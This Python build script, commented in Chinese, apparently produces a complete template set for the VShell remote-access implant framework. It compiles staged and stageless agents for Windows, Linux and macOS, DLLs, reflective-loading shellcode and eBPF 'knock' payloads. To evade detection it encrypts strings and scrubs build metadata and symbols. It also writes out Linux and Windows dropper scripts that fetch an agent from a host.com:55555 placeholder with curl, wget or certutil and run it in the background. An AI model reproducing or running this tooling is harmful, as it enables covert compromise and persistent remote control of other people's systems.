#!/usr/bin/env python3
"""一键生成 VShell 4.9.3 机制 1:1 全量自研模板库（own_assets/，在 130 上运行）。

输出文件与原版 assets/embed_fs 完全同名同数量（共 91 个模板文件 + manifest.json）：
  stage/      16（4 Windows PIC 内存跳转 Stage exe + 8 Linux memfd Stage + 4 Darwin 纯 Go Stage）
  shellcode/  16（4 双模式 RDI Agent exe + 对应 4 .bin + 4 .c + 4 .raw.txt）
  stageless/  44（5 模式 tcp/ws/kcp/dns/oss × 8 平台架构 纯 Go Agent + 4 eBPF 正向 XDP 载荷）
  dll/        10（5 模式 × windows amd64/i386 c-shared DLL）
  script/     4（linux.sh / windows.bat / dllLoader.go / go.mod，与原版格式/占位 token 对齐）
  bin/        1（上游开源 UPX Linux amd64，经 apt 下载包提取，不安装系统包）

所有模板均带且仅带 1 处 20480B 0x19 配置占位区（stage/shellcode .bin 另带 9 个 Stage 占位各 1 次）。
不读取、不复制任何原版模板二进制。
"""
import argparse
import hashlib
import json
import os
import secrets
import shutil
import stat
import subprocess
import sys
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor

HOST_PATS = [bytes([k]) * 4 for k in (1, 9, 3, 4, 5, 6, 7, 8)]
PORT_PAT = b"\xd9\x03"
CFG_PAT = b"\x19" * 0x5000

LINUX_PLATFORMS = {
    "linux_amd64": ("linux", "amd64"),
    "linux_i386": ("linux", "386"),
    "linux_arm": ("linux", "arm"),
    "linux_arm64": ("linux", "arm64"),
    "darwin_amd64": ("darwin", "amd64"),
    "darwin_arm64": ("darwin", "arm64"),
}
WIN_PLATFORMS = {
    "windows_amd64.exe": ("windows", "amd64"),
    "windows_i386.exe": ("windows", "386"),
}
ALL_PLATS = {**WIN_PLATFORMS, **LINUX_PLATFORMS}
STAGELESS_MODES = ("tcp", "ws", "kcp", "dns", "oss")
DLL_MODES = ("tcp", "ws", "kcp", "dns", "oss")


def run(cmd, env=None, cwd=None):
    e = dict(os.environ)
    if env:
        e.update(env)
    subprocess.run(cmd, check=True, env=e, cwd=cwd)


def check_cfg_count(path):
    d = open(path, "rb").read()
    c = d.count(CFG_PAT)
    if c != 1:
        raise SystemExit(f"ERROR config region count={c} in {path} (size={len(d)})")


def check_stage_ph(path):
    d = open(path, "rb").read()
    for i, p in enumerate(HOST_PATS):
        if d.count(p) != 1:
            raise SystemExit(f"ERROR host pattern {i} count={d.count(p)} in {path}")
    if d.count(PORT_PAT) != 1:
        raise SystemExit(f"ERROR port pattern count={d.count(PORT_PAT)} in {path}")


GO_BIN = "go"
GO_WIN_BIN = None
STRCRYPT_BIN = ""
WORK_ROOT = ""
SCRUB_SYMS_PY = os.path.join(os.path.dirname(os.path.abspath(__file__)), "scrub_symbols.py")


def make_strcrypt_copy(agent_dir):
    """复制源码到临时目录并运行 AST 字符串字面量加密（不污染原始源码树）。"""
    base = os.path.join(WORK_ROOT or tempfile.gettempdir(), "sc_copies")
    os.makedirs(base, exist_ok=True)
    tmp_root = tempfile.mkdtemp(prefix="c_" + secrets.token_hex(4) + "_", dir=base)
    dst = os.path.join(tmp_root, "agent")
    shutil.copytree(agent_dir, dst, ignore=shutil.ignore_patterns("scripts", ".git"))
    run([STRCRYPT_BIN, "-dir", os.path.join(dst, "internal", "agent")])
    return dst, tmp_root


def postprocess_go_binary(path):
    scrub_buildinfo(path)
    if os.path.exists(SCRUB_SYMS_PY):
        run([sys.executable, SCRUB_SYMS_PY, path])
    # Windows PE 去除 Go 内部链接残留的空 .symtab 节头（不影响程序运行，消除多余节特征）
    if path.endswith(".exe"):
        try:
            hdr = open(path, "rb").read()
        except OSError:
            hdr = b""
        if hdr[:2] == b"MZ" and b".symtab" in hdr[:2048]:
            objcopy = "i686-w64-mingw32-objcopy" if "i386" in path or "windows_386" in path else "x86_64-w64-mingw32-objcopy"
            run([objcopy, "--remove-section=.symtab", path, path + ".tmpobj"])
            shutil.move(path + ".tmpobj", path)



def scrub_buildinfo(path):
    """擦除 Go buildinfo 头部魔数，配合 -X runtime.buildVersion= 使 go version -m 无法识别版本与模块信息（对齐原版）。"""
    d = bytearray(open(path, "rb").read())
    magic = b"\xff Go buildinf:"
    idx = d.find(magic)
    if idx >= 0:
        d[idx:idx + 32] = b"\x00" * 32
        with open(path, "r+b") as f:
            f.seek(0)
            f.write(d)


def _go_bin_for(goos):
    if goos == "windows" and GO_WIN_BIN:
        return GO_WIN_BIN
    return GO_BIN


def go_build_bin(agent_dir, goos, goarch, out_path, extra_env=None, extra_ldflags="", tags=""):
    env = {
        "CGO_ENABLED": "0",
        "GOOS": goos,
        "GOARCH": goarch,
    }
    if goarch == "arm":
        env["GOARM"] = "5"
    if extra_env:
        env.update(extra_env)
    if goos == "windows":
        extra_ldflags = (extra_ldflags + " -H windowsgui").strip()
    ld = "-s -w -buildid= -X runtime.buildVersion=" + ((" " + extra_ldflags) if extra_ldflags else "")
    cmd = [_go_bin_for(goos), "build", "-trimpath"]
    if tags:
        cmd += ["-tags", tags]
    cmd += ["-ldflags", ld, "-o", out_path, "./cmd/corebin"]
    if STRCRYPT_BIN and os.path.exists(STRCRYPT_BIN):
        cdir, tmp_root = make_strcrypt_copy(agent_dir)
        try:
            run(cmd, env=env, cwd=cdir)
        finally:
            shutil.rmtree(tmp_root, ignore_errors=True)
    else:
        run(cmd, env=env, cwd=agent_dir)
    postprocess_go_binary(out_path)
    check_cfg_count(out_path)


def build_stageless(agent_dir, work, out_dir):
    sl_dir = os.path.join(out_dir, "stageless")
    os.makedirs(sl_dir, exist_ok=True)
    tasks = []
    for m in STAGELESS_MODES:
        for pname, (goos, goarch) in ALL_PLATS.items():
            dst = os.path.join(sl_dir, f"{m}_{pname}")
            tasks.append((m, goos, goarch, dst))

    def job(t):
        m, goos, goarch, dst = t
        go_build_bin(agent_dir, goos, goarch, dst, tags=f"proto_{m}")
        return dst

    with ThreadPoolExecutor(max_workers=4) as ex:
        for res in ex.map(job, tasks):
            print(f"[stageless] OK {os.path.basename(res)} ({os.path.getsize(res)}B)", flush=True)

def build_dll(agent_dir, work, out_dir):
    dll_dir = os.path.join(out_dir, "dll")
    os.makedirs(dll_dir, exist_ok=True)
    tasks = []
    for m in DLL_MODES:
        for arch, cc in (("amd64", "x86_64-w64-mingw32-gcc"), ("386", "i686-w64-mingw32-gcc")):
            arch_name = "amd64" if arch == "amd64" else "i386"
            outp = os.path.join(dll_dir, f"{m}_windows_{arch_name}.dll")
            tasks.append((m, arch, cc, outp))

    def job(t):
        m, arch, cc, outp = t
        cmd = [_go_bin_for("windows"), "build", "-buildmode=c-shared", "-trimpath"]
        cmd += ["-tags", f"proto_{m}", "-ldflags", "-s -w -buildid= -X runtime.buildVersion=",
                "-o", outp, "./cmd/corebin-dll"]
        denv = {"CGO_ENABLED": "1", "GOOS": "windows", "GOARCH": arch, "CC": cc}
        if STRCRYPT_BIN and os.path.exists(STRCRYPT_BIN):
            cdir, tmp_root = make_strcrypt_copy(agent_dir)
            try:
                run(cmd, env=denv, cwd=cdir)
            finally:
                shutil.rmtree(tmp_root, ignore_errors=True)
        else:
            run(cmd, env=denv, cwd=agent_dir)
        hdr = os.path.splitext(outp)[0] + ".h"
        if os.path.exists(hdr):
            os.remove(hdr)
        postprocess_go_binary(outp)
        check_cfg_count(outp)
        return outp

    with ThreadPoolExecutor(max_workers=3) as ex:
        for res in ex.map(job, tasks):
            print(f"[dll] OK {os.path.basename(res)} ({os.path.getsize(res)}B)", flush=True)

def build_linux_stage(agent_dir, out_dir):
    st_dir = os.path.join(out_dir, "stage")
    os.makedirs(st_dir, exist_ok=True)
    src = os.path.join(agent_dir, "stage", "stage_linux.c")
    # 纯 syscall freestanding 静态编译：零 GLIBC 依赖、无 INTERP、页对齐 4KB（避免 arm64 64KB 空洞）
    base_flags = [
        "-Os", "-s", "-nostdlib", "-static", "-ffreestanding", "-fno-builtin",
        "-fno-pie", "-no-pie", "-fno-stack-protector", "-fomit-frame-pointer",
        "-fno-asynchronous-unwind-tables", "-fno-ident", "-ffunction-sections", "-fdata-sections",
        "-Wl,--build-id=none", "-Wl,--gc-sections", "-Wl,-z,max-page-size=4096", "-Wl,-e,_start",
    ]
    specs = [
        ("amd64", "gcc", [], "l64   ", "l64"),
        ("i386", "i686-linux-gnu-gcc", ["-m32"], "l32   ", "l32"),
        ("arm", "arm-linux-gnueabihf-gcc", ["-marm"], "a32   ", "a32"),
        ("arm64", "aarch64-linux-gnu-gcc", [], "a64   ", "a64"),
    ]
    for arch, cc, aflags, tok, code in specs:
        for mode, extra in (("tcp", []), ("ws", ["-DUSE_HTTP"])):
            outp = os.path.join(st_dir, f"{mode}_linux_{arch}")
            cmd = [cc, *base_flags, *aflags, f'-DPLATFORM_TOKEN="{tok}"', f'-DPLATFORM_CODE="{code}"',
                   "-o", outp, src, *extra]
            run(cmd)
            b = open(outp, "rb").read()
            if b"GLIBC_" in b:
                raise SystemExit(f"ERROR unexpected GLIBC dependency in {outp}")
            os.chmod(outp, 0o755)
            check_stage_ph(outp)
            print(f"[stage-linux] OK {mode}_linux_{arch} ({os.path.getsize(outp)}B)", flush=True)

def build_darwin_stage(agent_dir, out_dir, work_dir):
    sys.path.insert(0, os.path.join(agent_dir, "shellcode"))
    from build_darwin_pic import build_darwin_pic_stages
    build_darwin_pic_stages(os.path.join(agent_dir, "shellcode"),
                            os.path.join(out_dir, "stage"), work_dir)


def build_ebpf(agent_dir, work, out_dir):
    sl_dir = os.path.join(out_dir, "stageless")
    os.makedirs(sl_dir, exist_ok=True)
    bpf_obj = os.path.join(work, "knock.bpf.o")
    run(["clang", "-O2", "-g0", "-target", "bpfel", "-Wall", "-Wno-unused-value",
         "-c", os.path.join(agent_dir, "ebpf", "knock.bpf.c"), "-o", bpf_obj])
    embed_copy = os.path.join(agent_dir, "internal", "agent", "knock.bpf.o")
    shutil.copyfile(bpf_obj, embed_copy)
    print(f"[ebpf] BPF object compiled ({os.path.getsize(bpf_obj)}B)", flush=True)

    tasks = []
    for arch in ("amd64", "arm64"):
        for tp in ("tcp", "ws"):
            dst = os.path.join(sl_dir, f"ebpf_{tp}_linux_{arch}")
            tasks.append((tp, arch, dst))

    def job(t):
        tp, arch, dst = t
        # proto_ebpf 链入完整 XDP 加载器，proto_<tp> 链入对应传输，不再复制普通模板
        go_build_bin(agent_dir, "linux", arch, dst, tags=f"proto_{tp} proto_ebpf")
        os.chmod(dst, 0o755)
        return dst

    with ThreadPoolExecutor(max_workers=2) as ex:
        for res in ex.map(job, tasks):
            print(f"[ebpf] OK {os.path.basename(res)} ({os.path.getsize(res)}B)", flush=True)

def build_win_shellcode_and_stage(agent_dir, work, out_dir):
    sc_dir = os.path.join(out_dir, "shellcode")
    st_dir = os.path.join(out_dir, "stage")
    os.makedirs(sc_dir, exist_ok=True)
    os.makedirs(st_dir, exist_ok=True)
    bt_out = os.path.join(work, "win_sc_out")
    run([sys.executable, os.path.join(agent_dir, "shellcode", "build_templates.py"),
         "--work", os.path.join(work, "win_sc_work"), bt_out])
    for mode in ("tcp", "ws"):
        for arch in ("amd64", "i386"):
            base = f"{mode}_windows_{arch}"
            for ext in (".bin", ".c", ".raw.txt"):
                shutil.copyfile(os.path.join(bt_out, "shellcode", base + ext),
                                os.path.join(sc_dir, base + ext))
            shutil.copyfile(os.path.join(bt_out, "stage", base + ".exe"),
                            os.path.join(st_dir, base + ".exe"))

    ld_dir = os.path.join(work, "loader_bins")
    run(["bash", os.path.join(agent_dir, "loader", "build_loader.sh"), ld_dir])
    combos = [("tcp", "amd64", "amd64"), ("tcp", "i386", "386"), ("ws", "amd64", "amd64"), ("ws", "i386", "386")]

    def job(c):
        mode, arch, goarch = c
        raw_pe = os.path.join(work, f"agent_win_{mode}_{goarch}.exe")
        go_build_bin(agent_dir, "windows", goarch, raw_pe, tags=f"proto_{mode}")
        dual_pe = os.path.join(work, f"dual_win_{mode}_{arch}.exe")
        run([sys.executable, os.path.join(agent_dir, "scripts", "make_dual_pe.py"),
             raw_pe, os.path.join(ld_dir, f"rdi_loader_windows_{arch}.bin"), dual_pe])
        check_cfg_count(dual_pe)
        return mode, arch, dual_pe

    with ThreadPoolExecutor(max_workers=2) as ex:
        for mode, arch, dual_pe in ex.map(job, combos):
            dst = os.path.join(sc_dir, f"{mode}_windows_{arch}.exe")
            shutil.copyfile(dual_pe, dst)
            print(f"[shellcode-exe] OK {mode}_windows_{arch}.exe ({os.path.getsize(dst)}B, dual-mode RDI, proto_{mode})", flush=True)

def build_scripts_and_upx(out_dir, work, upx_bin_path=""):
    sc_dir = os.path.join(out_dir, "script")
    bin_dir = os.path.join(out_dir, "bin")
    os.makedirs(sc_dir, exist_ok=True)
    os.makedirs(bin_dir, exist_ok=True)

    # 4 个脚本模板与原版机制/文本 1:1 对齐（保留原版占位 token，由服务端 /slt 与 loader 下载分支替换；
    # 换行统一 LF、文件名与模块名对齐原版 embed_fs_script，避免 PowerShell 回退多进程特征与模块名暴露）
    linux_sh = 'export PATH=$PATH:/bin:/usr/bin:/sbin:/usr/local/bin:/usr/sbin\nmkdir -p /tmp\ncd /tmp\ntouch /usr/local/bin/writeablex >/dev/null 2>&1 && cd /usr/local/bin/\ntouch /usr/libexec/writeablex >/dev/null 2>&1 && cd /usr/libexec/\ntouch /usr/bin/writeablex >/dev/null 2>&1 && cd /usr/bin/\nrm -rf /usr/local/bin/writeablex /usr/libexec/writeablex /usr/bin/writeablex\nexport PATH=$PATH:$(pwd)\n\nl64="host.com:55555/?h=host.com&p=55555&t=tp&a=l64&stage=true"\nl32="host.com:55555/?h=host.com&p=55555&t=tp&a=l32&stage=true"\na64="host.com:55555/?h=host.com&p=55555&t=tp&a=a64&stage=true"\na32="host.com:55555/?h=host.com&p=55555&t=tp&a=a32&stage=true"\n\nv="agent"\nrm -rf $v\n\nARCH=$(uname -m)\nif [ ${ARCH}x = "x86_64x" ]; then\n    (curl -fsSL -m180 $l64 -o $v||wget -T180 -q $l64 -O $v||python -c \'import urllib;urllib.urlretrieve("http://\'$l64\'", "\'$v\'")\')\nelif [ ${ARCH}x = "i386x" ]; then\n    (curl -fsSL -m180 $l32 -o $v||wget -T180 -q $l32 -O $v||python -c \'import urllib;urllib.urlretrieve("http://\'$l32\'", "\'$v\'")\')\nelif [ ${ARCH}x = "i686x" ]; then\n    (curl -fsSL -m180 $l32 -o $v||wget -T180 -q $l32 -O $v||python -c \'import urllib;urllib.urlretrieve("http://\'$l32\'", "\'$v\'")\')\nelif [ ${ARCH}x = "aarch64x" ]; then\n    (curl -fsSL -m180 $a64 -o $v||wget -T180 -q $a64 -O $v||python -c \'import urllib;urllib.urlretrieve("http://\'$a64\'", "\'$v\'")\')\nelif [ ${ARCH}x = "armv7lx" ]; then\n    (curl -fsSL -m180 $a32 -o $v||wget -T180 -q $a32 -O $v||python -c \'import urllib;urllib.urlretrieve("http://\'$a32\'", "\'$v\'")\')\nfi\n\nchmod +x $v\n(nohup $(pwd)/$v > /dev/null 2>&1 &) || (nohup ./$v > /dev/null 2>&1 &) || (nohup /usr/bin/$v > /dev/null 2>&1 &) || (nohup /usr/libexec/$v > /dev/null 2>&1 &) || (nohup /usr/local/bin/$v > /dev/null 2>&1 &) || (nohup /tmp/$v > /dev/null 2>&1 &)\n#'
    win_bat = '@echo off\nsetlocal enabledelayedexpansion\n\nset u64="http://host.com:55555/?h=host.com&p=55555&t=tp&a=w64&stage=true"\nset u32="http://host.com:55555/?h=host.com&p=55555&t=tp&a=w32&stage=true"\nset v="C:\\Users\\Public\\agent.exe"\ndel %v%\nfor /f "tokens=*" %%A in (\'wmic os get osarchitecture ^| findstr 64\') do (\n    set "ARCH=64"\n)\nif "%ARCH%"=="64" (\n    certutil.exe -urlcache -split -f %u64% %v%\n) else (\n    certutil.exe -urlcache -split -f %u32% %v%\n)\n\nstart "" %v%\nexit /b 0'
    dll_loader_go = 'package main\n\nimport (\n\t"syscall"\n\t"time"\n)\n\nfunc main() {\n\tsyscall.MustLoadDLL("tcp_windows_amd64.dll")\n\tfor {\n\t\ttime.Sleep(time.Hour * 1)\n\t}\n}\n'
    go_mod = 'module embed_fs_script\n\ngo 1.22\n'
    open(os.path.join(sc_dir, "linux.sh"), "w", encoding="utf-8", newline="").write(linux_sh)
    open(os.path.join(sc_dir, "windows.bat"), "w", encoding="utf-8", newline="").write(win_bat)
    open(os.path.join(sc_dir, "dllLoader.go"), "w", encoding="utf-8", newline="").write(dll_loader_go)
    open(os.path.join(sc_dir, "go.mod"), "w", encoding="utf-8", newline="").write(go_mod)

    # UPX：优先使用 --upx-bin / OWN_UPX_BIN 指定的预置二进制（避免离线环境 apt 下载失败）；
    # 未指定时再尝试 apt-get download upx-ucl 解包提取（不改系统包状态）。
    dst_upx = os.path.join(bin_dir, "upx_linux_amd64")
    preset = upx_bin_path or os.environ.get("OWN_UPX_BIN", "")
    if preset and os.path.exists(preset):
        shutil.copyfile(preset, dst_upx)
        os.chmod(dst_upx, 0o755)
    else:
        upx_work = os.path.join(work, "upx_pkg")
        os.makedirs(upx_work, exist_ok=True)
        run(["apt-get", "download", "upx-ucl"], cwd=upx_work)
        debs = [f for f in os.listdir(upx_work) if f.endswith(".deb")]
        if not debs:
            raise SystemExit("upx-ucl deb not downloaded")
        run(["dpkg-deb", "-x", os.path.join(upx_work, debs[0]), os.path.join(upx_work, "root")])
        upx_bin = ""
        for cand in ("usr/bin/upx", "usr/bin/upx-ucl"):
            p = os.path.join(upx_work, "root", cand)
            if os.path.exists(p):
                upx_bin = p
                break
        if not upx_bin:
            raise SystemExit("upx binary not found inside upx-ucl deb")
        shutil.copyfile(upx_bin, dst_upx)
        os.chmod(dst_upx, 0o755)
    ver = subprocess.check_output([dst_upx, "--version"], text=True).splitlines()[0]
    print(f"[upx] ready UPX ({os.path.getsize(dst_upx)}B): {ver}")


def write_manifest(out_dir, elapsed):
    entries = []
    for root, _dirs, files in os.walk(out_dir):
        for fn in sorted(files):
            p = os.path.join(root, fn)
            rel = os.path.relpath(p, out_dir).replace("\\", "/")
            if rel == "manifest.json":
                continue
            data = open(p, "rb").read()
            entries.append({
                "path": rel,
                "size": len(data),
                "sha256": hashlib.sha256(data).hexdigest(),
            })
    manifest = {
        "origin": "self-written clean-room templates (full-own-payload branch)",
        "built_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "build_seconds": round(elapsed, 2),
        "file_count": len(entries),
        "files": entries,
    }
    with open(os.path.join(out_dir, "manifest.json"), "w") as f:
        json.dump(manifest, f, indent=2)
    print(f"[manifest] total {len(entries)} files -> {out_dir}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--agent-dir", required=True, help="agent/ 源码目录")
    ap.add_argument("--out", required=True, help="own_assets 输出目录")
    ap.add_argument("--work", default="", help="构建中间目录（默认自动临时目录）")
    ap.add_argument("--go", default="go", help="默认 Go 工具链二进制路径")
    ap.add_argument("--go-win", default="", help="Windows 模板专用 Go 工具链路径（如 Go 1.20.14，默认同 --go）")
    ap.add_argument("--upx-bin", default="", help="预置 UPX Linux amd64 二进制路径（离线构建时避免 apt 下载）")
    ap.add_argument("--no-strcrypt", action="store_true", help="关闭 AST 字符串字面量加密（仅调试用）")
    args = ap.parse_args()

    global GO_BIN, GO_WIN_BIN, STRCRYPT_BIN, WORK_ROOT
    GO_BIN = args.go
    GO_WIN_BIN = args.go_win or args.go
    agent_dir = os.path.abspath(args.agent_dir)
    out_dir = os.path.abspath(args.out)
    work = os.path.abspath(args.work) if args.work else tempfile.mkdtemp(prefix="own_assets_work_")
    if os.path.exists(out_dir):
        shutil.rmtree(out_dir)
    os.makedirs(out_dir, exist_ok=True)
    os.makedirs(work, exist_ok=True)
    WORK_ROOT = work

    if not getattr(args, "no_strcrypt", False):
        sc_src = os.path.join(os.path.dirname(os.path.abspath(__file__)), "strcrypt", "main.go")
        sc_out = os.path.join(work, "strcrypt_bin")
        run([GO_BIN, "build", "-trimpath", "-ldflags", "-s -w", "-o", sc_out, sc_src])
        STRCRYPT_BIN = sc_out
        print(f"[strcrypt] ready AST string encryptor ({os.path.getsize(sc_out)}B)", flush=True)

    t0 = time.time()
    # 先生成 eBPF .o（后续 linux go build 依赖它），再并行顺序构建其余组件
    build_ebpf(agent_dir, work, out_dir)
    build_stageless(agent_dir, work, out_dir)
    build_dll(agent_dir, work, out_dir)
    build_win_shellcode_and_stage(agent_dir, work, out_dir)
    build_linux_stage(agent_dir, out_dir)
    build_darwin_stage(agent_dir, out_dir, os.path.join(work, "darwin_stage_work"))
    build_scripts_and_upx(out_dir, work, upx_bin_path=args.upx_bin)
    write_manifest(out_dir, time.time() - t0)
    shutil.rmtree(os.path.join(work, "sc_copies"), ignore_errors=True)


if __name__ == "__main__":
    main()
